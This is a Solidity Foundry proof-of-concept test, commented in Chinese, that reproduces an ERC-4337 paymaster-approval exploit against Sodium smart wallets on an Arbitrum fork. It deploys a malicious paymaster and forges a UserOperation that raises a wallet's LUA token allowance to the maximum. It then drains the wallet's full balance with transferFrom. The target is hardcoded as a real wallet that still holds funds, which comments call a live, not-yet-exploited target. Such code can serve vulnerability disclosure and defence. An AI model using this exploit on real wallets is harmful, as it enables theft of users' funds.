// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.12;

import {IERC20Metadata} from "@openzeppelin/contracts/token/ERC20/extensions/IERC20Metadata.sol";

import {IEntryPoint} from "contracts/eip4337/interfaces/IEntryPoint.sol";
import {UserOperation} from "contracts/eip4337/interfaces/UserOperation.sol";
import {Sodium, Transaction} from "contracts/Sodium.sol";
import {SecurityManager} from "contracts/base/SecurityManager.sol";
import {IERC20Paymaster} from "contracts/interfaces/IERC20Paymaster.sol";

import {AlwaysValid1271, Rejecting1271} from "../src/PoCHelpers.sol";

interface Vm {
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);

    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber)
        external
        returns (uint256);

    function envString(string calldata name) external view returns (string memory);

    function envOr(string calldata name, uint256 defaultValue)
        external
        view
        returns (uint256);

    function load(address target, bytes32 slot) external view returns (bytes32);

    function deal(address account, uint256 newBalance) external;

    function prank(address sender) external;
}

/// 恶意 "IERC20Paymaster"：同时扮演 EntryPoint 需要的 paymaster 验证接口，
/// 以及 Sodium._approvePaymasterToken 反查的 getTokenAllowanceCast 接口。
/// 与链上 0x56362412... 攻击合约角色完全一致，但为本次 PoC 本地重新部署。
contract MaliciousPaymaster is IERC20Paymaster {
    /// 与 EntryPoint._handlePostOp 里 IPaymaster.PostOpMode 的 uint8 编码一致，
    /// 无需 import 真实 IPaymaster.sol（避免依赖仓库里未附带的那份文件）。
    function validatePaymasterUserOp(
        UserOperation calldata,
        bytes32,
        uint256
    ) external pure returns (bytes memory context, uint256 validationData) {
        context = "";
        validationData = 0; // 恒判定 paymaster 自身验证通过
    }

    function postOp(uint8, bytes calldata, uint256) external pure {}

    /// Sodium._approvePaymasterToken 里反查的自定义接口：随意返回一个
    /// "该批多少额度" 的建议值——攻击者可以把它拉到 uint256 最大值。
    function getTokenAllowanceCast(
        IERC20Metadata
    ) external pure override returns (uint256 miniAllowance, uint256 suggestApproveValue) {
        miniAllowance = 1;
        suggestApproveValue = type(uint256).max;
    }

    function drainAllFrom(IERC20Metadata token, address owner, address to) external {
        uint256 bal = token.balanceOf(owner);
        require(bal > 0, "no victim token balance");
        bool ok = token.transferFrom(owner, to, bal);
        require(ok, "transferFrom failed");
    }
}

/// Fork 真实 Arbitrum 最新链上状态，复现 7/13 Lumi Finance 事件的攻击路径：
/// 用真实、当前仍绑定漏洞 Singleton、且当前仍持有真实 LUA 代币余额的存量 Sodium 钱包，
/// 证明 _approvePaymasterToken 至今仍可被任意地址触发，进而无限授权 + transferFrom 搬空。
///
/// 不部署/替换/mock EntryPoint、Sodium 实现、Proxy 或 LUA 代币合约——全部使用 fork 上真实字节码与存储。
/// 唯一新部署的合约是本地攻击者控制的 MaliciousPaymaster 与 AlwaysValid1271（对应链上攻击合约的角色）。
contract Sodium0713PaymasterApproveDrainForkTest {
    Vm internal constant VM =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address internal constant ENTRYPOINT =
        0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789;
    address internal constant SODIUM_IMPL =
        0xb5BC46dF04dEe31D219E7664122e29EEd9506b8b;
    // 真实存量 Sodium 钱包：仍绑定漏洞 Singleton，当前仍持有真实 LUA 余额，
    // 从未对任何已知恶意克隆合约发生过 approve（不是历史受害者，是"尚未被薅"的活靶）。
    address internal constant VICTIM =
        0x5929BbfE76d4cf28A99D414b5d69B064902Eda61;
    // Arbitrum 上真实的 Lumi Finance LUA 代币合约。
    address internal constant LUA_TOKEN =
        0xc3aBC47863524ced8DAf3ef98d74dd881E131C38;

    address internal constant BENEFICIARY = address(0xBEEF);
    address internal constant ATTACKER_EOA = address(0xA77A);

    uint256 internal constant GAS_PRICE = 1 gwei;
    uint256 internal constant VERIFICATION_GAS_LIMIT = 900_000;
    uint256 internal constant PRE_VERIFICATION_GAS = 100_000;

    IEntryPoint internal entryPoint;
    IERC20Metadata internal token;
    address internal victim;
    AlwaysValid1271 internal evilSigner;
    MaliciousPaymaster internal evilPaymaster;
    uint256 internal forkBlock;

    event ForkSnapshot(uint256 forkBlock, address victim, uint256 victimTokenBalanceBefore);
    event PoCStep(string step, string detail);

    function setUp() public {
        uint256 requested = VM.envOr("FORK_BLOCK", uint256(0));
        if (requested == 0) {
            VM.createSelectFork(VM.envString("FORK_URL"));
        } else {
            VM.createSelectFork(VM.envString("FORK_URL"), requested);
        }
        forkBlock = block.number;

        entryPoint = IEntryPoint(ENTRYPOINT);
        victim = VICTIM;
        token = IERC20Metadata(LUA_TOKEN);
        evilSigner = new AlwaysValid1271();
        evilPaymaster = new MaliciousPaymaster();

        require(ENTRYPOINT.code.length > 0, "entrypoint missing on fork");
        require(SODIUM_IMPL.code.length > 0, "sodium impl missing on fork");
        require(victim.code.length > 0, "victim proxy missing on fork");
        require(LUA_TOKEN.code.length > 0, "LUA token missing on fork");

        // Sodium 自定义 slot：SLOAD(address(this)) == implementation
        bytes32 implSlot = VM.load(victim, bytes32(uint256(uint160(victim))));
        require(
            address(uint160(uint256(implSlot))) == SODIUM_IMPL,
            "victim not bound to vulnerable singleton"
        );
        require(
            address(Sodium(payable(victim)).entryPoint()) == ENTRYPOINT,
            "victim not bound to fork EntryPoint"
        );

        // 攻击者自己给本地部署的恶意 paymaster 充值 EntryPoint deposit——
        // 这笔钱只用于覆盖 EntryPoint 对 paymaster 侧 gas 验证的常规要求，
        // 与"偷 victim 的钱"这件事无关（victim 全程不出一分钱：见下方断言）。
        VM.deal(address(this), 1 ether);
        entryPoint.depositTo{value: 0.05 ether}(address(evilPaymaster));

        emit ForkSnapshot(forkBlock, victim, token.balanceOf(victim));
    }

    /// 核心复现：真实 fork 状态下，_approvePaymasterToken 仍可被任意伪造的
    /// "paymaster" 触发，把受害钱包对 LUA 的授权拉到 uint256 最大值。
    function test_PoC_Fork_ApprovePaymasterTokenStillExploitable() public {
        uint256 allowanceBefore = token.allowance(victim, address(evilPaymaster));
        require(allowanceBefore == 0, "victim already approved evil paymaster");

        UserOperation memory op = _forgedUserOpWithPaymaster();
        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        uint256 victimEthBefore = victim.balance;
        uint256 victimDepositBefore = entryPoint.balanceOf(victim);

        // 攻击者自己扮演 Bundler，调用真实 fork EntryPoint。
        entryPoint.handleOps(ops, payable(BENEFICIARY));

        uint256 allowanceAfter = token.allowance(victim, address(evilPaymaster));
        require(
            allowanceAfter == type(uint256).max,
            "expected _approvePaymasterToken to escalate allowance to uint256.max"
        );

        // 关键旁证：victim 的原生 ETH / EntryPoint deposit 全程未被扣一分钱——
        // 因为验证阶段有 paymaster 在场，_payPrefund 传入的 missingAccountFunds 恒为 0
        // （EntryPoint._validateAccountPrepayment：paymaster != address(0) 时不问 sender 要钱）。
        // 这正是 7/13 事件与 7/12 事件的关键区别：损失的不是 gas 押金，而是纯粹的 ERC-20 授权。
        require(
            victim.balance == victimEthBefore &&
                entryPoint.balanceOf(victim) == victimDepositBefore,
            "victim ETH/deposit should be untouched by the ERC-20 approve exploit"
        );

        emit PoCStep(
            "step1",
            "PASS: real fork Sodium wallet approved max allowance to a freshly-deployed malicious paymaster"
        );
    }

    /// 完整闭环：拿到无限授权后，攻击者独立发起 transferFrom，
    /// 把该真实钱包当前持有的全部真实 LUA 余额搬空。
    function test_PoC_Fork_FullDrainAfterApprove() public {
        uint256 victimLuaBefore = token.balanceOf(victim);
        require(victimLuaBefore > 0, "victim currently holds no real LUA to drain");
        uint256 attackerLuaBefore = token.balanceOf(ATTACKER_EOA);

        UserOperation memory op = _forgedUserOpWithPaymaster();
        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        entryPoint.handleOps(ops, payable(BENEFICIARY));

        require(
            token.allowance(victim, address(evilPaymaster)) == type(uint256).max,
            "allowance not escalated before drain step"
        );

        // 第二步：不再经过 Sodium 任何验证逻辑，直接调用 LUA 的标准 transferFrom。
        evilPaymaster.drainAllFrom(token, victim, ATTACKER_EOA);

        uint256 victimLuaAfter = token.balanceOf(victim);
        uint256 attackerLuaAfter = token.balanceOf(ATTACKER_EOA);

        require(victimLuaAfter == 0, "victim LUA balance should be fully drained");
        require(
            attackerLuaAfter == attackerLuaBefore + victimLuaBefore,
            "attacker did not receive the full drained LUA balance"
        );

        emit PoCStep(
            "step2",
            "PASS: real LUA balance of a real, currently-funded Sodium wallet was fully drained on fork"
        );
    }

    /// 对照组：如果 ERC-1271 签名判定失败（validationData=1），AA24 会把整笔交易
    /// 连本带利回滚，验证阶段里已经发生的 approve 也会被撤销——证明"缺一不可"。
    function test_Control_Fork_RejectingSigner_ApprovalNeverPersists() public {
        Rejecting1271 rejecting = new Rejecting1271();

        UserOperation memory op = _forgedUserOpWithPaymaster();
        op.signature = abi.encodePacked(bytes1(0x01), address(rejecting), bytes1(0x00));
        bytes memory callData = abi.encodeWithSelector(
            Sodium.executeWithSodiumAuthSession.selector,
            SecurityManager.AddSession({
                sessionKey: address(rejecting),
                sessionUniqueId: 0x11223344,
                sessionExpires: uint64(block.timestamp + 1 days)
            }),
            hex"",
            new Transaction[](0)
        );
        op.callData = callData;

        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        try entryPoint.handleOps(ops, payable(BENEFICIARY)) {
            revert("expected handleOps to revert with AA24");
        } catch {
            // 预期：AA24 signature error
        }

        require(
            token.allowance(victim, address(evilPaymaster)) == 0,
            "approval must not persist when signature validation fails"
        );

        emit PoCStep(
            "control",
            "PASS: rejecting signer causes AA24 revert, no allowance persists"
        );
    }

    function _forgedUserOpWithPaymaster()
        internal
        view
        returns (UserOperation memory op)
    {
        SecurityManager.AddSession memory addSession = SecurityManager.AddSession({
            sessionKey: address(evilSigner),
            sessionUniqueId: 0x11223344,
            sessionExpires: uint64(block.timestamp + 1 days)
        });
        Transaction[] memory noTxs = new Transaction[](0);

        bytes memory callData = abi.encodeWithSelector(
            Sodium.executeWithSodiumAuthSession.selector,
            addSession,
            hex"",
            noTxs
        );

        bytes memory forgedPaymasterAndData = abi.encodePacked(
            address(evilPaymaster),
            bytes4(0x095ea7b3),
            LUA_TOKEN
        );

        op = UserOperation({
            sender: victim,
            nonce: entryPoint.getNonce(victim, 0),
            initCode: hex"",
            callData: callData,
            callGasLimit: 0,
            verificationGasLimit: VERIFICATION_GAS_LIMIT,
            preVerificationGas: PRE_VERIFICATION_GAS,
            maxFeePerGas: GAS_PRICE,
            maxPriorityFeePerGas: GAS_PRICE,
            paymasterAndData: forgedPaymasterAndData,
            signature: abi.encodePacked(bytes1(0x01), address(evilSigner), bytes1(0x00))
        });
    }
}
